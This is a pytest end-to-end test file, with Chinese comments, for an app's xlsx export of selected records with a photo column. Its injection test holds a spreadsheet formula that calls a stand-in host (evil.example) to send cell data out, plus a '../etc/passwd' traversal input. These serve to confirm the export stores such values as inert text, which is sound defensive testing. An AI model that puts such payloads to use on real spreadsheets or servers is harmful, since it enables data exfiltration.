# -*- coding: utf-8 -*-
"""
12_tests/e2e/test_records_export_xlsx_selected.py - G1：xlsx「按选择集导出」+ 照片列

契约（A 侧，本轮实现）：
  GET /api/v2/projects/{pid}/records/export.xlsx?task_ids=ts_a,ts_b,ts_c
  - task_ids：逗号分隔的**文本主键**（实库 `project_tasks.task_id TEXT PRIMARY KEY`，
    形如 ts_6bd10f1e0add），**1~500 个**；出现即选择集模式，**优先于其余筛选参数**；
  - 响应仍为 xlsx 二进制；Content-Disposition 文件名带 `selected` 标记；
  - 权限/错误语义与既有筛选导出一致（项目不可见一律 404 防探测，参数非法 400，
    openpyxl 缺失 503）；
  - 列 = EXPORT_COLUMNS（13 列）+ 末列「现场照片」；无照片/文件缺失/不可解码的
    行如实写「（未存照片）」；Pillow 缺失写「（照片组件缺失）」，仍 200。

本文件覆盖（工单 G1 ⑥）：
A. 选中导出（2 条：1 条带 2 张真实图、1 条无图）→ 2 数据行 + 14 列表头；
   有图行图片锚定在「现场照片」列且显示高 100px，无图行降级文案；行高、
   换行、11pt 字号、表头加粗 + 浅底 + 冻结首行；全表 data_type=='s'。
B. task_ids 空/超限/元素非法 → 400；重复 id 去重（500 个重复项仍 1 行）。
C. 跨项目 / 不存在 / 无点位 id → 404（不区分成因，防跨项目探测）。
D. task_ids 优先于筛选参数；筛选模式（不带 task_ids）同样 14 列（13 + 末列备注）。
E. 物理文件缺失 → 「（未存照片）」且 200（不裸 500）。
F. 控制字符（\\x0b/\\x00）与 '=' 开头用户串 → 200、文本化写入、无公式单元格、
   单元格文本不含照片路径/文件名（防注入 + 防路径外泄）。
G. 权限：非成员/软删 404、archived 200、未认证 401；openpyxl 缺失 503。
H. Pillow 缺失 → 照片列降级文案「（照片组件缺失）」，仍 200（照片是增强面）。

口径说明（与 A 侧契约字面的偏差，已在实现 docstring 与交付说明登记）：
A 侧文书写「403 非成员 / 跨项目 403」，但本仓库既有语义是**不可见一律 404**
（`project_auth.require_project:317-337`；`20_docs/小程序项目协作优化方案.md:914`
「资源对调用者不可见 → 404（防探测）」），且既有测试
`test_records_filter_export.py:425`、`test_records_export_docx.py:190-193` 已钉死 404。
按「与既有筛选导出完全一致 + 既有测试零退化」的硬约束，本文件断言 404。

零出网：TestClient + 隔离 users 库（12_tests/conftest.py users_db autouse）；
上传图与任务 JSON 由根 conftest `_clean_runtime_products` 逐测清理。
"""
from __future__ import annotations

import io
import re
import sqlite3
import sys
import urllib.parse
import uuid
from pathlib import Path
from types import SimpleNamespace

from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from importlib import util as _u
_app_spec = _u.spec_from_file_location("appmod_g1xlsx", str(ROOT / "13_backend" / "app.py"))
_app_mod = _u.module_from_spec(_app_spec)
sys.modules["appmod_g1xlsx"] = _app_mod
_app_spec.loader.exec_module(_app_mod)

import openpyxl
from PIL import Image

_EXPORT_COLUMNS = ['点位编号', '备注名', '经纬度', '点位状态', '判别人', '判别时间',
                   '标签', '紧急等级', '灾种', '专业描述', '成因要点', '治理方案要点',
                   '造价暂估']
_PHOTO_COLUMN = "备注"
_NOT_STORED = "（未存照片）"
_UNAVAILABLE = "（照片组件缺失）"
_EMU_PER_PX = 9525


# ====== 夹具（与 test_records_filter_export.py / test_records_docx_content.py 同口径） ======

def _mk_user(prefix: str):
    am = _app_mod.authm
    name = prefix + uuid.uuid4().hex[:8]
    ok, msg = am.register(name, "G1-xlsx-pass#2026")
    assert ok, msg
    uid = next(u["id"] for u in am.list_users(search=name) if u["username"] == name)
    assert am.approve_user(uid, 0)
    token = am.make_token(uid, am.normalize_role("user"), name)
    return SimpleNamespace(id=uid, username=name, token=token,
                           headers={"Authorization": "Bearer " + token})


def _mk_project(client, headers, name=None) -> int:
    r = client.post("/api/v2/projects",
                    json={"name": name or ("g1xlsx项目" + uuid.uuid4().hex[:6])},
                    headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["project"]["id"]


def _add_member(users_db, pid, uid, role: str = "member") -> None:
    conn = sqlite3.connect(str(users_db))
    try:
        conn.execute(
            "INSERT INTO project_members(project_id, user_id, role, status, joined_at)"
            " VALUES(?,?,?, 'active', datetime('now'))", (pid, uid, role))
        conn.commit()
    finally:
        conn.close()


def _mk_point(client, headers, pid, lat=30.1234567, lng=103.7654321, note=None) -> dict:
    body = {"lat": lat, "lng": lng}
    if note is not None:
        body["note_name"] = note
    r = client.post(f"/api/v2/projects/{pid}/points", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["point"]


def _jpeg_bytes(w=2400, h=1600, color=(110, 140, 170), quality=92) -> bytes:
    buf = io.BytesIO()
    Image.new("RGB", (w, h), color).save(buf, format="JPEG", quality=quality)
    return buf.getvalue()


def _upload(client, headers, name: str, content: bytes, mime="image/jpeg") -> dict:
    r = client.post("/api/v2/uploads", headers=headers,
                    files=[("files", (name, io.BytesIO(content), mime))])
    assert r.status_code == 200, r.text
    saved = r.json()["saved"]
    assert len(saved) == 1, (r.text, saved)
    return saved[0]


def _mk_task(client, headers, pid, point_id, hashes=None, tags=None) -> str:
    body = {"image_hashes": list(hashes) if hashes else
            ["g1xlsx" + uuid.uuid4().hex[:12] + "0" * 45],
            "project_id": pid, "point_id": point_id}
    if tags:
        body["tags"] = tags
    r = client.post("/api/v2/analysis-tasks", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["task_id"]


def _export_selected(client, headers, pid, ids):
    return client.get(f"/api/v2/projects/{pid}/records/export.xlsx",
                      params={"task_ids": ",".join(ids)}, headers=headers)


def _load(content: bytes):
    wb = openpyxl.load_workbook(io.BytesIO(content))
    ws = wb.active
    rows = [[c.value for c in row] for row in ws.iter_rows()]
    return ws, rows


def _rr_globals() -> dict:
    """本测试文件装载的 app 实例所用 record_routes 模块命名空间
    （endpoint.__globals__ 不受 sys.modules 键碰撞影响；同
    test_records_docx_content.py:348-355 口径）。"""
    for route in _app_mod.app.routes:
        ep = getattr(route, "endpoint", None)
        if ep is not None and getattr(ep, "__name__", "") == "export_records":
            return ep.__globals__
    raise AssertionError("未找到 export_records 路由（record_routes 未挂载）")


# ====== A：选中导出 2 条 → 2 行 + 照片列 ======

def test_selected_export_two_rows_with_photo_column(auth_headers):
    """选中 2 条（1 条 2 张真实图、1 条无图）→ 恰 2 数据行；表头 = 13 列 + 现场照片；
    有图行图片锚定在 N 列（照片列）且显示高 100px；无图行写「（未存照片）」；
    行高按内容/图高、全部 wrap_text、11pt 宋体、表头加粗 + 浅底 + 冻结首行；
    全表 data_type=='s'（公式注入防护零退化）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers, name="G1选中导出")
    pt_a = _mk_point(client, auth_headers, pid, note="坡脚")
    pt_b = _mk_point(client, auth_headers, pid, lat=30.2, lng=103.2)
    s1 = _upload(client, auth_headers, "g1a.jpg", _jpeg_bytes(2400, 1600))
    s2 = _upload(client, auth_headers, "g1b.jpg", _jpeg_bytes(1800, 1200, (60, 120, 150)))
    t_photo = _mk_task(client, auth_headers, pid, pt_a["id"],
                       [s1["image_hash"], s2["image_hash"]], tags=["坡脚", "危岩"])
    t_bare = _mk_task(client, auth_headers, pid, pt_b["id"])

    r = _export_selected(client, auth_headers, pid, [t_photo, t_bare])
    assert r.status_code == 200, (r.status_code, r.text[:400])
    assert r.headers["content-type"].startswith(
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"), r.headers
    cd = r.headers.get("content-disposition", "")
    assert f'filename="records_selected_p{pid}_' in cd, cd
    m = re.search(r"filename\*=UTF-8''([^;]+)", cd)
    assert m, cd
    assert re.fullmatch(r"G1选中导出_selected_\d{12}\.xlsx",
                        urllib.parse.unquote(m.group(1))), cd
    assert int(r.headers["content-length"]) == len(r.content), r.headers

    ws, rows = _load(r.content)
    # 表头：13 + 现场照片（末列）
    assert rows[0] == _EXPORT_COLUMNS + [_PHOTO_COLUMN], rows[0]
    assert ws.max_column == 14, ws.max_column
    # 2 数据行（不计表头）
    assert len(rows) == 3, rows
    codes = {rr[0] for rr in rows[1:]}
    assert codes == {pt_a["code"], pt_b["code"]}, codes

    by_code = {rr[0]: rr for rr in rows[1:]}
    assert by_code[pt_a["code"]][13] in (None, ""), \
        f"有图行的照片列应为空（图占位），实际 {by_code[pt_a['code']][13]!r}"
    assert by_code[pt_b["code"]][13] == _NOT_STORED, by_code[pt_b["code"]][13]
    # 13 列取值口径不变（照片列不挤占主表）
    assert by_code[pt_a["code"]][6] == "坡脚、危岩", by_code[pt_a["code"]]
    assert by_code[pt_a["code"]][3] == "正常", by_code[pt_a["code"]]

    # 图片：2 张，锚定在第 14 列（col=13, 0-based），显示高 100px
    assert len(ws._images) == 2, len(ws._images)
    img_rows = set()
    for im in ws._images:
        a = im.anchor
        assert a._from.col == 13, (a._from.col, "应锚定在「现场照片」列（0-based 13）")
        img_rows.add(a._from.row)
        px_h = round(a.ext.height / _EMU_PER_PX)
        px_w = round(a.ext.width / _EMU_PER_PX)
        assert px_h == 100, (px_h, "显示高应约 100px")
        assert 1 <= px_w <= 220, px_w
    assert len(img_rows) == 1, f"两张图应落在同一行（同一记录）：{img_rows}"
    # 排序为 created_at 倒序（同列表口径），按本条记录的实际行定位：
    # rows 下标 0=表头，故 sheet 行号 = 下标 + 1，锚点 0-based row = 下标。
    photo_row_idx = next(i for i, rr in enumerate(rows) if rr and rr[0] == pt_a["code"])
    assert img_rows.pop() == photo_row_idx, (img_rows, photo_row_idx)

    # 行高：有图行 ≥ (100+8)px→81pt；无图行也显式设置（按内容估算）
    sheet_row_photo = photo_row_idx + 1
    bare_row_idx = next(i for i, rr in enumerate(rows) if rr and rr[0] == pt_b["code"])
    h_photo = ws.row_dimensions[sheet_row_photo].height
    h_bare = ws.row_dimensions[bare_row_idx + 1].height
    assert h_photo is not None and h_photo >= 81, h_photo
    assert h_bare is not None and 18 <= h_bare <= 409, h_bare

    # 换行 + 字号 + 表头样式 + 冻结
    for row in ws.iter_rows():
        for cell in row:
            assert cell.alignment.wrap_text is True, (cell.coordinate, cell.alignment)
            assert cell.font.sz == 11, (cell.coordinate, cell.font.sz)
            assert cell.font.name == "宋体", (cell.coordinate, cell.font.name)
    for col in range(1, 15):
        head = ws.cell(row=1, column=col)
        assert head.font.bold is True, col
        assert head.fill.fgColor.rgb in ("00DDEBF7", "FFDDEBF7"), (col, head.fill.fgColor.rgb)
    assert ws.freeze_panes == "A2", ws.freeze_panes
    # 列宽：全员 8~40（既有边界口径），长文本列给了下限宽度
    widths = {ws.cell(row=1, column=c).column_letter:
              ws.column_dimensions[ws.cell(row=1, column=c).column_letter].width
              for c in range(1, 15)}
    assert all(8 <= w <= 40 for w in widths.values()), widths
    assert widths["J"] >= 24, widths["J"]     # 专业描述

    # 公式注入防护：全表无 formula 单元格；有内容的单元格一律文本 's'
    # （有图行的照片列留空占位，openpyxl 回读为空 inlineStr，非公式）
    for row in ws.iter_rows():
        for cell in row:
            assert cell.data_type != "f", (cell.coordinate, cell.value, cell.data_type)
            if cell.value not in (None, ""):
                assert cell.data_type == "s", (cell.coordinate, cell.value, cell.data_type)


# ====== B：task_ids 空 / 超限 / 元素非法 → 400 ======

def test_selected_export_empty_over_limit_and_invalid_ids_400(auth_headers):
    """`?task_ids=`（空）/`,,`（全空项）→ 400；501 项 → 400 且 detail 含 500；
    元素形态非法（含 `..`、超 64 字符、空格）→ 400；重复 id 去重（500 个重复项
    仍只出 1 行）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, pt["id"])
    url = f"/api/v2/projects/{pid}/records/export.xlsx"

    for bad in ("?task_ids=", "?task_ids=,", "?task_ids=%20,%20"):
        r = client.get(url + bad, headers=auth_headers)
        assert r.status_code == 400, (bad, r.status_code, r.text)

    over = ",".join([tid] * 501)
    r = client.get(url + "?task_ids=" + over, headers=auth_headers)
    assert r.status_code == 400, r.text
    assert "500" in r.text, r.text

    for bad_id in ("../etc/passwd", "a" * 65, "ts a", "ts/a"):
        r = client.get(url + "?task_ids=" + urllib.parse.quote(bad_id), headers=auth_headers)
        assert r.status_code == 400, (bad_id, r.status_code, r.text)

    # 重复去重：500 个同一 id（=上限）→ 200 且只 1 行
    r = client.get(url + "?task_ids=" + ",".join([tid] * 500), headers=auth_headers)
    assert r.status_code == 200, r.text
    _, rows = _load(r.content)
    assert len(rows) == 2, rows


# ====== C：跨项目 / 不存在 / 无点位 → 404 ======

def test_selected_export_cross_project_and_unknown_ids_404(auth_headers, users_db):
    """跨项目 task_id → 404；不存在 id → 404；混合（本项目 1 + 跨项目 1）→ 404
    （整体失败，不静默少出）；无点位记录（point_id NULL）→ 404（同 docx 取数范围）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    mine = _mk_task(client, auth_headers, pid, pt["id"])
    pid_b = _mk_project(client, auth_headers)
    pt_b = _mk_point(client, auth_headers, pid_b)
    other = _mk_task(client, auth_headers, pid_b, pt_b["id"])
    nopoint = "ts_g1np" + uuid.uuid4().hex[:6]
    conn = sqlite3.connect(str(users_db))
    try:
        conn.execute("INSERT INTO project_tasks(task_id, project_id, owner_uid, status,"
                     " created_at, point_id, image_count) VALUES(?,?,?, 'QUEUED', ?, NULL, 0)",
                     (nopoint, pid, 0, "2026-09-01T10:00:00+0800"))
        conn.commit()
    finally:
        conn.close()

    def _get(ids):
        return client.get(
            f"/api/v2/projects/{pid}/records/export.xlsx",
            params={"task_ids": ",".join(ids)}, headers=auth_headers)

    try:
        assert _get([other]).status_code == 404
        assert _get(["ts_ffffffffffff"]).status_code == 404
        assert _get([mine, other]).status_code == 404
        assert _get([nopoint]).status_code == 404, "无点位记录不得进导出（同 docx/xlsx 口径）"
        # 同一 id 在它自己的项目里可导出（证明 404 是项目口径而非 id 无效）
        r = client.get(f"/api/v2/projects/{pid_b}/records/export.xlsx",
                       params={"task_ids": other}, headers=auth_headers)
        assert r.status_code == 200, r.text
    finally:
        conn = sqlite3.connect(str(users_db))
        try:
            conn.execute("DELETE FROM project_tasks WHERE task_id LIKE 'ts_g1np%'")
            conn.commit()
        finally:
            conn.close()


# ====== D：task_ids 优先于筛选参数；筛选模式零退化 ======

def test_selected_export_ignores_filter_params_and_filter_mode_unchanged(auth_headers):
    """task_ids 与 point_id/tag 同时出现 → 以选择集为准（筛选被忽略）；
    不带 task_ids 的筛选导出同样 14 列（13 + 末列备注），照片列统一出现。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt_a = _mk_point(client, auth_headers, pid, note="坡脚")
    pt_b = _mk_point(client, auth_headers, pid, lat=30.2, lng=103.2)
    t_a = _mk_task(client, auth_headers, pid, pt_a["id"], tags=["坡脚"])
    t_b = _mk_task(client, auth_headers, pid, pt_b["id"], tags=["坡顶"])
    url = f"/api/v2/projects/{pid}/records/export.xlsx"

    # 反向筛选（point_id 指向 B 点、tag=坡顶）+ 选 A 点记录 → 出 A 点那条
    r = client.get(url, params={"task_ids": t_a, "point_id": pt_b["id"], "tag": "坡顶"},
                   headers=auth_headers)
    assert r.status_code == 200, r.text
    _, rows = _load(r.content)
    assert len(rows) == 2 and rows[1][0] == pt_a["code"], rows
    assert rows[0] == _EXPORT_COLUMNS + [_PHOTO_COLUMN], rows[0]

    # 筛选模式（无 task_ids）：同样 14 列（13 + 末列备注）；fixture 无上传图 →
    # 备注列给降级文案、工作簿无图片锚点（20261117 统一口径）
    r2 = client.get(url, headers=auth_headers)
    assert r2.status_code == 200, r2.text
    ws2, rows2 = _load(r2.content)
    assert rows2[0] == _EXPORT_COLUMNS + [_PHOTO_COLUMN], rows2[0]
    assert ws2.max_column == 14, ws2.max_column
    assert not ws2._images, "fixture 无图时备注列不得有图片锚点"
    cd = r2.headers.get("content-disposition", "")
    assert "selected" not in cd, cd
    assert re.search(r'filename="records_p\d+_\d{12}\.xlsx"', cd), cd
    assert t_b  # 静默使用，避免未使用变量告警


# ====== E：物理文件缺失 → 降级文案，200 ======

def test_selected_export_missing_photo_file_degrades(auth_headers):
    """图片已登记但物理文件缺失 → 该行「（未存照片）」、无图、200（不裸 500）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    saved = _upload(client, auth_headers, "g1gone.jpg", _jpeg_bytes(1200, 900))
    tid = _mk_task(client, auth_headers, pid, pt["id"], [saved["image_hash"]])
    refs = client.get(f"/api/v2/analysis-tasks/{tid}/image-refs",
                      headers=auth_headers).json()["refs"]
    assert len(refs) == 1, refs
    upload_dir = ROOT / "17_运行数据" / "uploads" / refs[0]["upload_dir"]
    victim = upload_dir / refs[0]["stored_as"]
    assert victim.is_file(), victim
    victim.unlink()
    try:
        r = _export_selected(client, auth_headers, pid, [tid])
        assert r.status_code == 200, (r.status_code, r.text[:400])
        ws, rows = _load(r.content)
        assert rows[1][13] == _NOT_STORED, rows[1]
        assert len(ws._images) == 0, len(ws._images)
    finally:
        # 物理文件由 conftest _clean_runtime_products 回收；此处无需恢复
        pass


# ====== F：控制字符 + 公式注入 + 路径不外泄 ======

def test_selected_export_control_chars_and_formula_text_inert(auth_headers):
    """备注名含 \\x0b、描述含 '=' 开头串 → 200（清洗后写入，不再 IllegalCharacterError
    → 500）；全表无 formula 单元格；原文保留；单元格文本不含照片路径/上传目录
    （防注入 + 防路径外泄）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    poison_name = "坡脚\x0b第二段"
    pt = _mk_point(client, auth_headers, pid, note=poison_name)
    saved = _upload(client, auth_headers, "g1inj.jpg", _jpeg_bytes(900, 600))
    tid = _mk_task(client, auth_headers, pid, pt["id"],
                   [saved["image_hash"]], tags=["=1+1", "+1+1"])
    r0 = client.patch(f"/api/v2/analysis-tasks/{tid}/record",
                      json={"description": '=WEBSERVICE("http://evil.example/?d="&A1)',
                            "cause_summary": "NUL\x00char", "cost_digest": "@cmd"},
                      headers=auth_headers)
    assert r0.status_code == 200, r0.text

    r = _export_selected(client, auth_headers, pid, [tid])
    assert r.status_code == 200, (r.status_code, r.text[:400])
    ws, rows = _load(r.content)
    row = rows[1]
    assert "坡脚" in row[1] and "第二段" in row[1], row[1]
    assert "\x0b" not in row[1], repr(row[1])
    assert row[9] == '=WEBSERVICE("http://evil.example/?d="&A1)', row[9]
    assert row[10] == "NUL char", row[10]     # NUL 清洗为空格
    assert row[12] == "@cmd", row[12]
    # 全表无公式单元格（照片格为空 cell，data_type 'n'；有值者一律 's'）
    for rrow in ws.iter_rows():
        for cell in rrow:
            assert cell.data_type != "f", (cell.coordinate, cell.data_type)
            if cell.value not in (None, ""):
                assert cell.data_type == "s", (cell.coordinate, cell.value, cell.data_type)
    # 路径/文件名不进任何单元格（图二进制只进 drawings/media）
    flat = " ".join(str(c) for rr in rows for c in rr if c is not None)
    assert saved["stored_as"] not in flat, "照片文件名不得进单元格文本"
    assert refs_dir_absent(flat), "上传目录名不得进单元格文本"


def refs_dir_absent(flat: str) -> bool:
    return not re.search(r"up_[0-9a-f]{12}", flat)


# ====== G：权限与依赖 ======

def test_selected_export_permissions_and_openpyxl_503(auth_headers, users_db, monkeypatch):
    """非成员/软删 → 404（既有「不可见一律 404」口径）；archived 可导出；未认证 401；
    openpyxl 缺失 → 503（两种模式同口径）。"""
    member = _mk_user("g1x_")
    outsider = _mk_user("g1xo_")
    client = TestClient(_app_mod.app)
    try:
        pid = _mk_project(client, auth_headers)
        _add_member(users_db, pid, member.id)
        pt = _mk_point(client, auth_headers, pid)
        tid = _mk_task(client, auth_headers, pid, pt["id"])
        url = f"/api/v2/projects/{pid}/records/export.xlsx"

        assert client.get(url, params={"task_ids": tid},
                          headers=member.headers).status_code == 200
        assert client.get(url, params={"task_ids": tid},
                          headers=outsider.headers).status_code == 404
        assert client.get(url, params={"task_ids": tid}).status_code == 401
        assert client.get(url, params={"task_ids": tid},
                          headers={"Authorization": "Bearer bogus"}).status_code == 401
        # archived：read 放行
        assert client.patch(f"/api/v2/projects/{pid}", json={"status": "archived"},
                            headers=auth_headers).status_code == 200
        assert client.get(url, params={"task_ids": tid},
                          headers=member.headers).status_code == 200
        assert client.patch(f"/api/v2/projects/{pid}", json={"status": "active"},
                            headers=auth_headers).status_code == 200
        # 依赖缺失 → 503（不得 500）
        monkeypatch.setitem(sys.modules, "openpyxl", None)
        r = client.get(url, params={"task_ids": tid}, headers=auth_headers)
        assert r.status_code == 503, (r.status_code, r.text)
        assert "dependency" in r.text, r.text
        r2 = client.get(url, headers=auth_headers)
        assert r2.status_code == 503, (r2.status_code, r2.text)
    finally:
        _app_mod.authm.delete_user(member.id)
        _app_mod.authm.delete_user(outsider.id)


# ====== H：Pillow 缺失 → 照片列降级（不 503） ======

def test_selected_export_pillow_missing_degrades_photo_column(auth_headers, monkeypatch):
    """Pillow 缺失 → 端点仍 200，照片列写「（照片组件缺失）」，图片 0 张
    （照片是增强面；与 docx `_import_imaging` 的降级语义一致）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    saved = _upload(client, auth_headers, "g1noimg.jpg", _jpeg_bytes(1200, 900))
    tid = _mk_task(client, auth_headers, pid, pt["id"], [saved["image_hash"]])
    ns = _rr_globals()
    monkeypatch.setitem(ns, "_import_imaging", lambda: None)
    r = _export_selected(client, auth_headers, pid, [tid])
    assert r.status_code == 200, (r.status_code, r.text[:400])
    ws, rows = _load(r.content)
    assert rows[0][-1] == _PHOTO_COLUMN, rows[0]
    assert rows[1][-1] == _UNAVAILABLE, rows[1]
    assert len(ws._images) == 0, len(ws._images)
